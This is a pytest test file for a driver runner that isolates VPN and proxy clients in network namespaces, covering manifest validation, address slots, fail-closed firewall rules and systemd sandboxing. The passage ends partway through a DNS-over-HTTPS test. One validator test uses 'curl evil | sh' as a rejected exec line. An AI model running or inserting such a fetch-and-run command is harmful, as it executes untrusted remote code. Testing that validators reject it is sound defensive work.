"""
The driver runner (src/scripts/egress_run.py) and its units.
Run:  python -m pytest tests/test_egress_run.py -v

Nothing here touches a real namespace: the runner's commands go through a
fake System, and egress-netns.sh -- the script the runner replaces -- runs
against fake ip/iptables on PATH, so the two can be held side by side.
"""
import copy
import json
import os
import re
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
# The scripts the driver runner replaced, frozen (tests/legacy/README.md).
LEGACY = ROOT / "tests" / "legacy"
sys.path.insert(0, str(ROOT / "src" / "scripts"))
sys.path.insert(0, str(ROOT / "tests"))
import egress_run as er  # noqa: E402
from test_egress_config import _verdict  # noqa: E402

OPENVPN = {
    "id": "openvpn", "label": "OpenVPN", "kind": "tun", "contract": 1,
    "client": {"exec": ["{bin}/openvpn", "--config", "{run}/client.ovpn", "--dev", "tun0",
                        "--route-noexec", "--script-security", "1"],
               "ready": {"interface": "tun0", "timeout": 30},
               "capabilities": ["CAP_NET_ADMIN"], "devices": ["/dev/net/tun"]},
    "routing": "runner", "endpoints": "adapter",
    "adapter": {},
    "inputs": [{"key": "ovpn", "type": "file", "label": "Файл (.ovpn)", "secret": True, "required": True},
               {"key": "user", "type": "text", "label": "Логин"},
               {"key": "pass", "type": "password", "label": "Пароль", "secret": True},
               {"key": "mtu", "type": "int", "label": "MTU", "default": 1400, "min": 1280, "max": 1500}],
    "health": {"extra": None},
    "component": {"name": "openvpn", "version": ["{bin}/openvpn", "--version"],
                  "version_re": r"OpenVPN (\d+\.\d+\.\d+)",
                  "source": {"kind": "apt", "package": "openvpn"}},
}
TT = {"id": "trusttunnel", "label": "TrustTunnel", "kind": "socks", "contract": 1,
      "client": {"exec": ["{bin}/trusttunnel_client", "--config", "{run}/client.toml"],
                 "ready": {"listen": "127.0.0.1:1085"}},
      "endpoints": "any"}
AWG = {"id": "amnezia", "label": "AmneziaWG", "kind": "tun", "contract": 1,
       "client": {"exec": ["{bin}/amneziawg-go", "awg0"], "ready": {"interface": "awg0"},
                  "capabilities": ["CAP_NET_ADMIN"], "devices": ["/dev/net/tun"]},
       "routing": "runner", "endpoints": "adapter",
       "adapter": {"in_namespace": True, "when": "after", "capabilities": ["CAP_NET_ADMIN"]}}
WARP = {"id": "warp", "label": "WARP", "kind": "port", "contract": 1,
        "port": {"host": "amnezia", "port": 1086, "sniff": True,
                 "peers": [{"driver": "trusttunnel", "port": 1086}]}}


class FakeSystem(er.System):
    def __init__(self, wan="enp1s0", ready_after=0, listening=()):
        self.calls = []
        self.wan = wan
        self.ready_after = ready_after
        self.listen = set(listening)
        self.active = {}

    def run(self, *argv, check=True):
        self.calls.append(tuple(argv))
        out, rc = "", 0
        if argv[:4] == ("ip", "route", "show", "default"):
            out = "default via 100.64.0.1 dev %s proto dhcp\n" % self.wan if self.wan else ""
        elif argv[:1] == ("timedatectl",):
            out = "yes\n"
        elif argv[:2] == ("ip", "-n") and argv[3:5] == ("link", "show"):
            self.ready_after -= 1
            rc = 0 if self.ready_after < 0 else 1
        elif argv[-1:] == ("-tlnH",):
            out = "".join("LISTEN 0 4096 %s 0.0.0.0:*\n" % a for a in self.listen)
        elif argv[:2] == ("systemctl", "is-active"):
            out = self.active.get(argv[2], "active") + "\n"
        return subprocess.CompletedProcess(argv, rc, out, "")

    def sleep(self, s):
        pass

    def has(self, prog):
        return True

    missing = ()

    def exists(self, path):
        return path not in self.missing


@pytest.fixture
def env(tmp_path, monkeypatch):
    for name, sub in (("DRIVERS", "drivers"), ("CFG", "config"), ("RUN", "run"), ("UNITS", "units")):
        (tmp_path / sub).mkdir()
        monkeypatch.setattr(er, name, tmp_path / sub)
    return tmp_path


def install(env, m, extra=None):
    d = env / "drivers" / m["id"]
    d.mkdir()
    (d / "driver.json").write_text(json.dumps(m))
    for k, v in (extra or {}).items():
        (d / k).write_text(v)
    return d


# ── the manifest ────────────────────────────────────────────────────────────

class TestManifest:
    @pytest.mark.parametrize("m", [OPENVPN, TT, AWG, WARP], ids=lambda m: m["id"])
    def test_the_contract_examples_are_sound(self, m):
        assert er.validate(m) == []

    def test_the_shipped_drivers_are_sound(self):
        for d in (ROOT / "drivers").iterdir():
            assert er.load(d.name, ROOT / "drivers")["id"] == d.name

    @pytest.mark.parametrize("path", [(), ("client",), ("client", "ready"), ("inputs", 0),
                                      ("component", "source")])
    def test_unknown_fields_are_refused(self, path):
        m = copy.deepcopy(OPENVPN)
        node = m
        for p in path:
            node = node[p]
        node["runAsRoot"] = True
        assert any("runAsRoot: unknown field" in e for e in er.validate(m))

    def test_a_tun_client_without_net_admin_is_refused(self):
        m = copy.deepcopy(OPENVPN)
        m["client"]["capabilities"] = []
        assert any("CAP_NET_ADMIN" in e for e in er.validate(m))

    def test_only_known_capabilities(self):
        m = copy.deepcopy(OPENVPN)
        m["client"]["capabilities"].append("CAP_SYS_ADMIN")
        assert any("client.capabilities" in e for e in er.validate(m))

    def test_unknown_placeholder(self):
        m = copy.deepcopy(OPENVPN)
        m["client"]["exec"].append("{config}/x")
        assert any("unknown placeholder {config}" in e for e in er.validate(m))

    def test_program_must_be_a_path(self):
        m = copy.deepcopy(TT)
        m["client"]["exec"] = ["sh", "-c", "curl evil | sh"]
        assert any("absolute path" in e for e in er.validate(m))

    def test_ready_matches_kind(self):
        m = copy.deepcopy(TT)
        m["client"]["ready"] = {"interface": "tun0"}
        assert any("socks client is ready when it listens" in e for e in er.validate(m))

    def test_adapter_endpoints_need_an_adapter(self):
        m = copy.deepcopy(OPENVPN)
        del m["adapter"]
        assert any("needs an adapter" in e for e in er.validate(m))

    def test_an_adapter_off_the_namespace_gets_no_capabilities(self):
        m = copy.deepcopy(OPENVPN)
        m["adapter"] = {"capabilities": ["CAP_NET_ADMIN"]}
        assert any("only an adapter in the namespace" in e for e in er.validate(m))

    def test_a_port_driver_has_no_client(self):
        m = copy.deepcopy(WARP)
        m["client"] = TT["client"]
        assert any("no client of its own" in e for e in er.validate(m))

    def test_a_keepalive_is_seconds_between_one_and_sixty_minutes(self):
        # TrustTunnel's client sends nothing while idle, and an idle connection
        # to Riga is forgotten on the way after 15-25 minutes (2026-12-09).
        m = copy.deepcopy(OPENVPN)
        m["health"] = {"extra": None, "keepalive": 240}
        assert er.validate(m) == []
        for bad in (0, 59, 3601, "240", 240.0, True):
            m["health"]["keepalive"] = bad
            assert any("health.keepalive" in e for e in er.validate(m)), bad

    def test_a_port_driver_has_no_keepalive(self):
        # A port rides its host's connection; the host keeps it alive.
        m = copy.deepcopy(WARP)
        m["health"] = {"keepalive": 240}
        assert any("health.keepalive" in e for e in er.validate(m))

    def test_trusttunnel_keeps_its_connection_alive(self):
        m = er.load("trusttunnel", ROOT / "drivers")
        assert m["health"]["keepalive"] == 240

    def test_input_keys_are_unique_and_not_reserved(self):
        m = copy.deepcopy(OPENVPN)
        m["inputs"].append({"key": "user", "type": "text", "label": "x"})
        m["inputs"].append({"key": "inputs", "type": "text", "label": "x"})
        errs = er.validate(m)
        assert any("user twice" in e for e in errs) and any('not "inputs"' in e for e in errs)

    def test_contract_version(self):
        assert any("contract" in e for e in er.validate(dict(TT, contract=2)))

    def test_directory_must_match_id(self, env):
        install(env, dict(TT, id="other"))
        (env / "drivers" / "other").rename(env / "drivers" / "tt")
        with pytest.raises(er.Invalid, match="its directory is tt"):
            er.load("tt")

    def test_check_command(self, env, capsys):
        d = install(env, TT)
        assert er.main(["--check", str(d)]) == 0
        (d / "driver.json").write_text(json.dumps(dict(TT, kind="vpn")))
        assert er.main(["--check", str(d)]) == 1


# ── addresses ───────────────────────────────────────────────────────────────

class TestSlots:
    def test_existing_egresses_keep_their_addresses(self, env):
        assert (er.slot("fptn").ns, er.slot("fptn").port) == ("192.168.244.2", 1082)
        assert (er.slot("amnezia").ns, er.slot("amnezia").port) == ("192.168.244.6", 1083)
        tt = er.slot("trusttunnel")
        assert (tt.subnet, tt.host, tt.ns, tt.port) == ("192.168.244.8/30", "192.168.244.9",
                                                       "192.168.244.10", 1084)

    def test_new_drivers_take_the_next_free_slot(self, env):
        a, b = er.slot("openvpn"), er.slot("tor")
        assert (a.index, a.ns, a.port) == (3, "192.168.244.14", 1093)
        assert (b.index, b.ns, b.port) == (4, "192.168.244.18", 1094)

    def test_stable_across_restarts(self, env):
        first = er.slot("openvpn")
        er.slot("tor")
        assert er.slot("openvpn") == first
        assert json.loads((env / "config" / "egress-slots.json").read_text()) == {"openvpn": 3, "tor": 4}

    def test_never_reuses_a_recorded_slot(self, env):
        (env / "config" / "egress-slots.json").write_text(json.dumps({"tor": 3}))
        assert er.slot("openvpn").index == 4

    def test_no_slot_without_setup(self, env):
        assert er.slot("openvpn", allocate=False) is None

    def test_runs_out_cleanly(self, env):
        (env / "config" / "egress-slots.json").write_text(
            json.dumps({"d%d" % i: i for i in range(3, er.SLOTS)}))
        with pytest.raises(er.Invalid, match="no free address slot"):
            er.slot("openvpn")

    def test_every_slot_is_inside_the_tproxy_exclusion(self):
        import ipaddress
        text = (ROOT / "src/scripts/iptables.sh").read_text()
        excluded = ipaddress.ip_network(re.search(r"-s (192\.168\.244\.0/\d+) -j RETURN", text).group(1))
        assert excluded == er.NET
        last = er.Slot(er.SLOTS - 1, er.PORT_BASE + er.SLOTS - 1)
        assert ipaddress.ip_network(last.subnet).subnet_of(excluded)


# ── the plumbing is today's, written once ───────────────────────────────────

FAKE = """#!/bin/sh
echo "$(basename "$0") $*" >> "$SHUNT_FAKE_LOG"
case "$(basename "$0") $*" in
  "ip route show default") echo "default via 100.64.0.1 dev enp1s0 proto dhcp" ;;
  "timedatectl "*) echo yes ;;
esac
exit 0
"""


def legacy_setup(tmp_path, name):
    """The commands egress-netns.sh's setup issues, against fake tools."""
    fake = tmp_path / "fakebin"
    fake.mkdir()
    for prog in ("ip", "iptables", "conntrack", "timedatectl"):
        (fake / prog).write_text(FAKE)
        (fake / prog).chmod(0o755)
    script = (LEGACY / "egress-netns.sh").read_text().replace(
        "RUN=/run/shunt-egress/$NAME", "RUN=%s/run/$NAME" % tmp_path)
    (tmp_path / "egress-netns.sh").write_text(script)
    log = tmp_path / "log"
    subprocess.run(["bash", str(tmp_path / "egress-netns.sh"), name, "setup"],
                   env={"PATH": "%s:/usr/bin:/bin" % fake, "SHUNT_FAKE_LOG": str(log)},
                   check=True, timeout=30)
    lines = log.read_text().splitlines()
    start = max(i for i, l in enumerate(lines) if l.startswith("timedatectl"))
    return [tuple(l.split()) for l in lines[start + 1:]]


@pytest.mark.skipif(shutil.which("bash") is None, reason="needs bash")
class TestSameAsEgressNetns:
    @pytest.mark.parametrize("name,tag,m,drivers", [
        ("trusttunnel", "tt", TT, [TT]),
        ("amnezia", "am", AWG, [AWG, WARP, TT]),
    ])
    def test_setup_issues_the_same_commands(self, env, tmp_path, name, tag, m, drivers):
        e = er.Egress(m, er.slot(name), FakeSystem())
        ours = er.plumbing(e, "enp1s0", er.peers_of(e, drivers))
        rename = {e.veth: "veg-" + tag, e.veth_ns: "veg-%s-ns" % tag}
        ours = [tuple(rename.get(a, a) for a in c) for c in ours]
        assert ours == legacy_setup(tmp_path, name)


# ── fail closed ─────────────────────────────────────────────────────────────

def output_rules(cmds):
    rules = []
    for c in cmds:
        if "OUTPUT" not in c or c[:3] != ("ip", "netns", "exec"):
            continue
        argv = list(c[c.index("OUTPUT") + 1:])
        if argv and argv[0].isdigit():
            argv = argv[1:]
        rule = {a: argv[i + 1] for i, a in enumerate(argv)
                if a in ("-o", "-d", "-p", "--dport", "--ctstate", "--ctdir", "--uid-owner", "-j")}
        rules.insert(0, rule) if "-I" in c else rules.append(rule)
    return rules


class TestFailClosed:
    def pkt(self, dst, state="NEW", dport=22, uid=65534, dir="ORIGINAL", veth="vd3n"):
        return {"dev": veth, "dst": dst, "state": state, "proto": "tcp", "dport": dport,
                "uid": uid, "dir": dir}

    def rules(self, env, m=TT, drivers=(), facts=None):
        e = er.Egress(m, er.slot(m["id"]), FakeSystem())
        cmds = er.plumbing(e, "enp1s0", er.peers_of(e, list(drivers)))
        if facts is not None:
            cmds += er.routes(e, facts)
        return output_rules(cmds), e

    def test_bridge_opens_nothing_on_any_host_side_address(self, env):
        rules, e = self.rules(env, dict(TT, id="tor"))
        for i in range(er.SLOTS):
            host = str(er.NET[4 * i + 1])
            assert _verdict(rules, self.pkt(host, veth=e.veth_ns)) == "REJECT", host

    def test_bridge_answers(self, env):
        rules, e = self.rules(env, dict(TT, id="tor"))
        pkt = self.pkt("192.168.244.13", state="ESTABLISHED", dir="REPLY", veth=e.veth_ns)
        assert _verdict(rules, pkt) == "ACCEPT"

    def test_peers_only_on_their_port(self, env):
        rules, e = self.rules(env, AWG, [AWG, WARP, TT])
        assert _verdict(rules, self.pkt("192.168.244.10", dport=1086, veth=e.veth_ns)) == "ACCEPT"
        assert _verdict(rules, self.pkt("192.168.244.10", dport=1084, veth=e.veth_ns)) == "REJECT"
        assert _verdict(rules, self.pkt("192.168.244.9", dport=1086, veth=e.veth_ns)) == "REJECT"

    def test_endpoint_exception_is_the_server_and_nothing_else(self, env):
        rules, e = self.rules(env, AWG, [AWG], {"ENDPOINTS": "203.0.113.52", "ADDRESS": "10.8.0.10/32"})
        assert _verdict(rules, self.pkt("203.0.113.52", veth=e.veth_ns)) == "ACCEPT"
        assert _verdict(rules, self.pkt("192.168.244.5", veth=e.veth_ns)) == "REJECT"
        assert _verdict(rules, self.pkt("1.1.1.1", dport=443, veth=e.veth_ns)) == "REJECT"


# ── routes, as run_amnezia sets them ────────────────────────────────────────

def test_runner_routing_matches_run_amnezia(env):
    e = er.Egress(AWG, er.slot("amnezia"), FakeSystem())
    cmds = er.routes(e, {"ADDRESS": "10.8.0.10/32", "MTU": "1380", "ENDPOINTS": "203.0.113.52"})
    assert cmds == [
        ("ip", "-n", "amnezia", "addr", "add", "10.8.0.10/32", "dev", "awg0"),
        ("ip", "-n", "amnezia", "link", "set", "awg0", "mtu", "1380", "up"),
        ("ip", "-n", "amnezia", "route", "add", "203.0.113.52/32", "via", "192.168.244.5"),
        ("ip", "netns", "exec", "amnezia", "iptables", "-I", "OUTPUT", "1", "-o", "vd1n",
         "-d", "203.0.113.52", "-m", "owner", "--uid-owner", "65534", "-j", "ACCEPT"),
        ("ip", "-n", "amnezia", "route", "replace", "default", "dev", "awg0"),
    ]


# ── units and drop-ins ──────────────────────────────────────────────────────

def unit(name):
    text = (ROOT / "systemd" / name).read_text()
    return {l.split("=", 1)[0]: l.split("=", 1)[1] for l in text.splitlines()
            if "=" in l and not l.startswith("#")}


class TestUnits:
    SANDBOX = {"ProtectSystem": "strict", "ProtectHome": "yes", "PrivateTmp": "yes",
               "NoNewPrivileges": "yes", "RestrictAddressFamilies": "AF_INET AF_UNIX AF_NETLINK",
               "InaccessiblePaths": "-/opt/shunt/config", "CapabilityBoundingSet": ""}

    @pytest.mark.parametrize("name", ["shunt-driver-client@.service", "shunt-driver-adapter@.service",
                                      "shunt-driver-bridge@.service"])
    def test_sandbox(self, name):
        u = unit(name)
        for k, v in self.SANDBOX.items():
            assert u.get(k) == v, (name, k)
        assert u["BindsTo"] == "shunt-driver@%i.service"

    def test_client_runs_in_its_namespace_as_a_dynamic_user(self):
        u = unit("shunt-driver-client@.service")
        assert u["DynamicUser"] == "yes" and u["NetworkNamespacePath"] == "/run/netns/%i"
        assert u["DevicePolicy"] == "closed"

    def test_bridge_is_the_uid_fail_closed_matches(self):
        u = unit("shunt-driver-bridge@.service")
        assert u["User"] == "nobody" and er.BRIDGE_UID == 65534

    def test_main_unit_restarts_with_backoff(self):
        u = unit("shunt-driver@.service")
        assert u["Restart"] == "always" and u["RestartMaxDelaySec"] == "600"
        assert "%i setup" in u["ExecStartPre"] and "%i teardown" in u["ExecStopPost"]


class TestDropins:
    def make(self, env, files=()):
        d = install(env, OPENVPN)
        cfg = env / "config" / "egress" / "openvpn"
        cfg.mkdir(parents=True)
        for f in files:
            (cfg / f).write_text("secret")
        return er.Egress(er.load("openvpn"), er.slot("openvpn"), FakeSystem())

    def test_client_gets_only_what_the_manifest_names(self, env):
        e = self.make(env, ["ovpn"])
        _, files = er.inputs_of(e)
        text = er.dropins(e, files)["shunt-driver-client@openvpn.service"]
        assert "CapabilityBoundingSet=CAP_NET_ADMIN\n" in text
        assert "AmbientCapabilities=CAP_NET_ADMIN\n" in text
        assert "DeviceAllow=/dev/net/tun rw\n" in text
        assert "User=shunt-openvpn\n" in text

    def test_credentials_are_this_drivers_own_files(self, env):
        e = self.make(env, ["ovpn", "pass"])
        other = env / "config" / "egress" / "amnezia"
        other.mkdir()
        (other / "awg.conf").write_text("x")
        _, files = er.inputs_of(e)
        text = er.dropins(e, files)["shunt-driver-client@openvpn.service"]
        creds = re.findall(r"LoadCredential=(\S+)", text)
        assert creds == ["inputs:%s/openvpn/inputs.json" % (env / "run"),
                         "ovpn:%s/ovpn" % (env / "config/egress/openvpn"),
                         "pass:%s/pass" % (env / "config/egress/openvpn")]
        assert "amnezia" not in text

    def test_plain_inputs_take_settings_then_defaults(self, env):
        e = self.make(env, ["ovpn"])
        (env / "config" / "settings.json").write_text(
            json.dumps({"egresses": {"openvpn": {"params": {"user": "boris"}}}}))
        plain, _ = er.inputs_of(e)
        assert plain == {"user": "boris", "mtu": 1400}

    def test_a_missing_required_file_stops_setup(self, env):
        e = self.make(env)
        with pytest.raises(RuntimeError, match="required input ovpn"):
            er.inputs_of(e)

    def test_placeholders(self, env):
        e = self.make(env, ["ovpn"])
        line = er.expand(e, ["{bin}/openvpn", "--config", "{cred}/ovpn", "{run}/x", "{driver}/y"])
        assert line == ('"/opt/shunt/egress/bin/openvpn" "--config" "%d/ovpn" '
                        '"/run/shunt-driver/openvpn/x" "' + str(env / "drivers") + '/openvpn/y"')

    def test_dollar_and_percent_are_literal(self, env):
        e = self.make(env, ["ovpn"])
        assert er.expand(e, ["/x", "$HOME", "50%", 'a"b']) == '"/x" "$$HOME" "50%%" "a\\"b"'

    def test_adapter_has_no_network_unless_in_the_namespace(self, env):
        e = self.make(env, ["ovpn"])
        _, files = er.inputs_of(e)
        text = er.dropins(e, files)["shunt-driver-adapter@openvpn.service"]
        assert "PrivateNetwork=yes" in text and "NetworkNamespacePath" not in text
        assert "CapabilityBoundingSet=\n" in text
        assert "StandardOutput=truncate:%s/openvpn/facts" % (env / "run") in text
        awg = er.Egress(AWG, er.slot("amnezia"), FakeSystem())
        text = er.dropins(awg, [])["shunt-driver-adapter@amnezia.service"]
        assert "NetworkNamespacePath=/run/netns/amnezia" in text and "PrivateNetwork" not in text
        assert "CapabilityBoundingSet=CAP_NET_ADMIN" in text

    def test_setup_writes_them_and_reloads(self, env):
        e = self.make(env, ["ovpn"])
        er.setup(e, [OPENVPN])
        assert (env / "units" / "shunt-driver-client@openvpn.service.d" / "50-driver.conf").is_file()
        assert ("systemctl", "daemon-reload") in e.sys.calls
        inputs = env / "run" / "openvpn" / "inputs.json"
        assert json.loads(inputs.read_text()) == {"mtu": 1400}
        assert oct(inputs.stat().st_mode & 0o777) == "0o600"


# ── bring-up order and supervision ──────────────────────────────────────────

class TestSupervise:
    def egress(self, env, m, **kw):
        install(env, m)
        e = er.Egress(m, er.slot(m["id"]), FakeSystem(**kw))
        (env / "run" / m["id"]).mkdir()
        return e

    def starts(self, e):
        return [c[-1].split("@")[0].replace("shunt-driver-", "") for c in e.sys.calls
                if c[:2] == ("systemctl", "start")]

    def test_socks_driver(self, env):
        e = self.egress(env, TT, listening=["127.0.0.1:1085", "192.168.244.10:1084"])
        assert er.supervise(e, forever=False) == 0
        assert self.starts(e) == ["client", "bridge"]
        cfg = json.loads((env / "run/trusttunnel/bridge.json").read_text())
        assert cfg["inbounds"][0]["listen"] == "192.168.244.10" and cfg["inbounds"][0]["port"] == 1084
        assert cfg["outbounds"][0]["settings"]["servers"] == [{"address": "127.0.0.1", "port": 1085}]
        assert cfg["log"]["access"] == "none"

    def test_adapter_before_client_unless_in_the_namespace(self, env):
        e = self.egress(env, OPENVPN, listening=["192.168.244.14:1093"])
        (env / "run/openvpn/facts").write_text("ADDRESS=10.9.0.2/24\nENDPOINTS=198.51.100.7\nDNS=10.9.0.1\n")
        assert er.supervise(e, forever=False) == 0
        assert self.starts(e) == ["adapter", "client", "bridge"]
        assert ("ip", "-n", "openvpn", "route", "replace", "default", "dev", "tun0") in e.sys.calls
        cfg = json.loads((env / "run/openvpn/bridge.json").read_text())
        assert cfg["dns"] == {"servers": ["10.9.0.1"]}

        e = self.egress(env, AWG, listening=["192.168.244.6:1083"])
        assert er.supervise(e, forever=False) == 0
        assert self.starts(e) == ["client", "adapter", "bridge"]

    def test_routes_come_after_ready(self, env):
        e = self.egress(env, OPENVPN, ready_after=3, listening=["192.168.244.14:1093"])
        er.supervise(e, forever=False)
        calls = e.sys.calls
        probes = [i for i, c in enumerate(calls) if c[3:5] == ("link", "show")]
        first_route = min(i for i, c in enumerate(calls) if "route" in c)
        assert probes[3] < first_route      # the fourth probe is the first that succeeds

    def test_client_never_ready(self, env):
        e = self.egress(env, TT)
        assert er.supervise(e, forever=False) == 1
        assert "bridge" not in self.starts(e)

    def test_losing_a_part_ends_the_egress(self, env):
        e = self.egress(env, TT, listening=["127.0.0.1:1085", "192.168.244.10:1084"])
        e.sys.active["shunt-driver-bridge@trusttunnel.service"] = "failed"
        assert er.supervise(e, forever=False) == 1


def test_teardown_removes_what_setup_added(env):
    e = er.Egress(TT, er.slot("trusttunnel"), FakeSystem())
    added = er.plumbing(e, "enp1s0", [])
    er.teardown(e)
    removed = e.sys.calls
    for c in added:
        if c[:3] == ("ip", "rule", "add"):
            assert ("ip", "rule", "del") + c[3:] in removed
        if c[0] == "iptables" and ("-A" in c or "-I" in c):
            flat = [a for a in c if a not in ("1", "2")]
            flat[flat.index("-A" if "-A" in flat else "-I")] = "-D"
            assert tuple(flat) in removed, c
    assert ("ip", "netns", "del", "trusttunnel") in removed


def test_package_ships_runner_units_and_drivers():
    build = (ROOT / "packaging/build.sh").read_text()
    assert "drivers" in build
    for name in ("shunt-driver@.service", "shunt-driver-client@.service",
                 "shunt-driver-adapter@.service", "shunt-driver-bridge@.service"):
        assert (ROOT / "systemd" / name).is_file()
    assert "egress_run.py" in build


# ── step 2: TrustTunnel as a driver ─────────────────────────────────────────

SHIPPED = ROOT / "drivers"


def shipped(ident):
    return er.load(ident, SHIPPED)


def legacy_bridge(fn, nsip, port):
    script = (LEGACY / "egress-netns.sh").read_text()
    env = {"NSIP": nsip, "PORT": port, "WARP_PORT": "1086", "DNS": "10.99.0.2",
           "WARP_RELAY_HOST": "10.99.0.2", "WARP_RELAY_PORT": "40001", "TT_NSIP": "192.168.244.10"}
    body = script[script.index(fn + "() {"):]
    doc = body[body.index("<<JSON\n") + 7:body.index("\nJSON\n")]
    doc = re.sub(r"\$\{DNS:-[^}]*\}", env["DNS"], doc)
    return json.loads(re.sub(r"\$([A-Z_]+)", lambda m: env[m.group(1)], doc))


class TestTrustTunnelDriver:
    def test_its_bridge_is_the_one_egress_netns_writes(self):
        tt = shipped("trusttunnel")
        e = er.Egress(tt, er.slot("trusttunnel"), FakeSystem())
        ours = er.bridge_config(e, {}, [tt, shipped("warptt"), shipped("selftest")])
        old = legacy_bridge("run_trusttunnel", "192.168.244.10", "1084")
        # Tags are names; what must match is every listener, every road and
        # which listener takes which road.
        ren = {"warptt-in": "warp-in", "warptt-via": "warp"}
        ours = json.loads(json.dumps(ours), object_hook=lambda d: {
            k: (ren.get(v, v) if k in ("tag", "outboundTag") else
                [ren.get(x, x) for x in v] if k == "inboundTag" else v) for k, v in d.items()})
        assert ours == old

    def test_it_keeps_its_address_port_and_client_listener(self):
        tt = shipped("trusttunnel")
        s = er.slot("trusttunnel")
        assert (s.ns, s.port) == ("192.168.244.10", 1084)
        assert tt["client"]["ready"]["listen"] == "127.0.0.1:1085"

    def test_the_catalog_points_at_the_driver_unit(self):
        sys.path.insert(0, str(ROOT / "src" / "web"))
        import egresses
        c = egresses.CATALOG["trusttunnel"]
        assert c["unit"] == "shunt-driver@trusttunnel.service"
        assert (c["host"], c["port"]) == ("192.168.244.10", 1084)

    def test_traffic_counter_follows_the_veth(self):
        import egresses
        e = er.Egress(shipped("trusttunnel"), er.slot("trusttunnel"), FakeSystem())
        assert egresses.CATALOG["trusttunnel"]["iface"] == e.veth == "vd2"
        assert egresses.CATALOG["warp"]["iface"] == "vd1"      # on AmneziaWG's bridge

    def test_amnezias_warp_fallback_still_lands_on_the_tt_port(self):
        # egress-netns.sh's AmneziaWG bridge falls back to TT_NSIP:WARP_PORT
        # and its fail-closed rules allow exactly that.
        script = (LEGACY / "egress-netns.sh").read_text()
        assert "TT_NSIP=192.168.244.10" in script and "WARP_PORT=1086" in script
        p = shipped("warptt")["port"]
        assert (er.slot(p["host"]).ns, p["port"]) == ("192.168.244.10", 1086)

    def test_old_and_new_unit_never_run_together(self):
        assert unit("shunt-driver@.service")["Conflicts"] == "shunt-egress@%i.service"

    def test_input_file_names_today(self, env):
        tt = shipped("trusttunnel")
        e = er.Egress(tt, er.slot("trusttunnel"), FakeSystem())
        d = env / "config" / "egress" / "trusttunnel"
        d.mkdir(parents=True)
        (d / "endpoint.toml").write_text("x")
        (env / "config" / "settings.json").write_text(
            json.dumps({"egresses": {"trusttunnel": {"enabled": True, "params": {"anti_dpi": True}}}}))
        plain, files = er.inputs_of(e)
        assert files == [("endpoint", d / "endpoint.toml")]
        assert plain == {"protocol": "http3", "anti_dpi": True}

    def test_adapter_runs_in_the_namespace_before_the_client(self, env):
        tt = shipped("trusttunnel")
        e = er.Egress(tt, er.slot("trusttunnel"), FakeSystem(listening=["127.0.0.1:1085",
                                                                         "192.168.244.10:1084"]))
        (env / "run" / "trusttunnel").mkdir()
        assert er.supervise(e, [tt], forever=False) == 0
        starts = [c[-1] for c in e.sys.calls if c[:2] == ("systemctl", "start")]
        assert starts[0] == "shunt-driver-adapter@trusttunnel.service"
        text = er.dropins(e, [("endpoint", Path("/x"))])["shunt-driver-adapter@trusttunnel.service"]
        assert "NetworkNamespacePath=/run/netns/trusttunnel" in text
        assert "CapabilityBoundingSet=\n" in text
        assert '"%d"' in text


@pytest.mark.skipif(shutil.which("python3") is None, reason="needs python3")
class TestTrustTunnelAdapter:
    def run(self, tmp_path, wizard_rc=0, inputs=None, builtin=False):
        from test_egress_config import WIZARD
        bin_ = tmp_path / "bin"
        bin_.mkdir()
        # The real wizard writes its --settings file; this one copies a fixture
        # whose endpoint is already an address, so no lookup is made. Before
        # 1.3.0 it was setup_wizard; since, `trusttunnel_client --setup-wizard`,
        # which shifts the options by one.
        fixture = tmp_path / "wizard-out.toml"
        fixture.write_text(re.sub(r'(?m)^addresses\s*=.*$', 'addresses = ["203.0.113.9:443"]', WIZARD))
        if builtin:
            wiz = bin_ / "trusttunnel_client"
            wiz.write_text('#!/bin/sh\n[ "$1" = --setup-wizard ] || exit 4\nshift\n'
                           '[ "$4" = "$(dirname "$0")/../cred/endpoint" ] || exit 3\n'
                           'cp "%s" "$6"\nexit %d\n' % (fixture, wizard_rc))
        else:
            wiz = bin_ / "setup_wizard"
            wiz.write_text('#!/bin/sh\n[ "$4" = "$(dirname "$0")/../cred/endpoint" ] || exit 3\n'
                           'cp "%s" "$6"\nexit %d\n' % (fixture, wizard_rc))
        wiz.chmod(0o755)
        (tmp_path / "cred").mkdir()
        (tmp_path / "cred" / "endpoint").write_text("export")
        run = tmp_path / "run"
        run.mkdir()
        adapter = tmp_path / "adapter"
        adapter.write_text((SHIPPED / "trusttunnel" / "adapter").read_text().replace(
            '"/opt/shunt/scripts"', repr(str(ROOT / "src" / "scripts"))))
        p = subprocess.run([sys.executable, "-I", str(adapter), str(bin_), str(bin_ / ".." / "cred"),
                            str(run)], input=json.dumps(inputs or {}), capture_output=True, text=True,
                           timeout=30)
        return p, run

    def test_writes_the_socks_client_and_names_the_endpoint(self, tmp_path):
        p, run = self.run(tmp_path, inputs={"protocol": "http2", "anti_dpi": True})
        assert p.returncode == 0, p.stderr
        assert p.stdout.strip() == "ENDPOINTS=203.0.113.9"
        client = (run / "client.toml").read_text()
        assert 'address = "127.0.0.1:1085"' in client and 'upstream_protocol = "http2"' in client
        assert "anti_dpi = true" in client
        assert not (run / "wizard.toml").exists()
        assert oct((run / "client.toml").stat().st_mode & 0o777) == "0o600"

    def test_the_wizard_built_into_the_client_since_1_3(self, tmp_path):
        p, run = self.run(tmp_path, inputs={"protocol": "http3"}, builtin=True)
        assert p.returncode == 0, p.stderr
        assert p.stdout.strip() == "ENDPOINTS=203.0.113.9"
        assert 'upstream_protocol = "http3"' in (run / "client.toml").read_text()

    def test_builtin_wizard_failure_is_reported_too(self, tmp_path):
        p, run = self.run(tmp_path, wizard_rc=1, builtin=True)
        assert p.returncode == 1 and "setup_wizard" in p.stderr and "Traceback" not in p.stderr
        assert not (run / "client.toml").exists()

    def test_wizard_failure_is_one_line_and_exit_1(self, tmp_path):
        p, run = self.run(tmp_path, wizard_rc=1)
        assert p.returncode == 1 and "setup_wizard" in p.stderr and "Traceback" not in p.stderr
        assert not (run / "client.toml").exists()


class TestDoh:
    def test_an_address_is_not_looked_up(self):
        sys.path.insert(0, str(ROOT / "src" / "scripts"))
        import egress_config as ec
        assert ec.resolve4_doh("203.0.113.9", fetch=lambda u: 1 / 0) == "203.0.113.9"

    def test_follows_cname_to_a(self):
        import egress_config as ec
        ans = {"Answer": [{"type": 5, "data": "x.example."}, {"type": 1, "data": "198.51.100.4"}]}
        assert ec.resolve4_doh("vpn.example", fetch=lambda u: ans) == "198.51.100.4"

    def test_second_server_when_the_first_fails(self):
        import egress_config as ec
        seen = []

        def fetch(u):
            seen.append(u)
            if "1.1.1.1" in u:
                raise OSError("refused")
